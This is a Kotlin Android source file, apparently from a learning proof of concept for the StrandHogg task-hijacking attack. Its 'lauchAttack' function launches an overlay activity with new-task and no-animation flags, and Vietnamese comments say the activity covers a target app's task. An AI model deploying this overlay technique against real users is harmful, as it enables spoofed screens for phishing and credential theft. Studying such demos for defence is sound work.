package com.learning.poc_strandhogg

import android.content.Intent
import android.os.Bundle
import android.view.View
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.enableEdgeToEdge
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.padding
import androidx.compose.material3.Button
import androidx.compose.material3.Scaffold
import androidx.compose.material3.Text
import androidx.compose.ui.Modifier
import androidx.compose.ui.unit.dp
import com.learning.poc_strandhogg.ui.theme.PoC_StrandHoggTheme

class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableEdgeToEdge()
        setContent {
            PoC_StrandHoggTheme {
                Scaffold(modifier = Modifier.fillMaxSize()) { innerPadding ->
                    Column(modifier = Modifier.padding(innerPadding).padding(16.dp)) {
                        Text(text = "MainActivity (Default Task)")
                        Spacer(modifier = Modifier.height(16.dp))
                        
//                        Button(onClick = {
//                            val intent = Intent(this@MainActivity, ReparentActivity::class.java)
//                            startActivity(intent)
//                        }) {
//                            Text(text = "Cách 2: Demo Reparenting")
//                        }
                        Button(onClick = {
                            lauchAttack()
                        }) { Text(text = "lauch attack: Demo StandHogg")}

                    }
                }
            }
        }
    }

    //sau khi kích hoạt thì activity này sẽ xuất hiện đè lên task của app mục tiêu,
    //(giống như trùm một cái thàm lên bàn vậy, nhìn vào bàn thì ta thấy cái thảm mà không thấy cái dưới thảm
    public fun lauchAttack(){
        val attack = Intent(this, Message::class.java);
        attack.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        attack.addFlags(Intent.FLAG_ACTIVITY_NO_ANIMATION)
        startActivity(attack)
    }
}